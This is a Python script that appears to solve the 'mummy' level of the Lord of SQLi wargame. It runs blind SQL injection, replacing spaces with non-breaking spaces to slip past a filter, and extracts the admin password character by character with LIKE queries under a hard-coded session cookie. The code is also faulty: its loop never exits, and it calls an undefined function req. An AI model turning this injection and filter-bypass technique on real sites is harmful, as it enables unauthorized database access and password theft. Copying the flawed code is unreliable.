import requests
import string

url = "https://los.rubiya.kr/chall/mummy_2e13c2a4483d845ce2d37f7c910f0f83.php"

def leak(payload):
    payload = f" 1 from prob_mummy where id='admin' and {payload}".replace(" ", chr(160))

    for c in payload:
        if ord(c) <= 32:
            print(repr(c))

    res = requests.get(f'{url}?query={payload}', cookies={'PHPSESSID': 'raf4svd9bun5g2r0sr3r9fh23v'})
    
    return res.text.lower().count("hello anonymous")

pw = ''
charset = string.digits + string.ascii_lowercase

while True:
    for char in charset:
        print("Trying:", char, '|', pw)

        if leak(f"pw like '{pw}{char}%'"):
            pw += char
            break
    
resp = req('', pw)

if "clear" in resp.lower():
    print("> Success")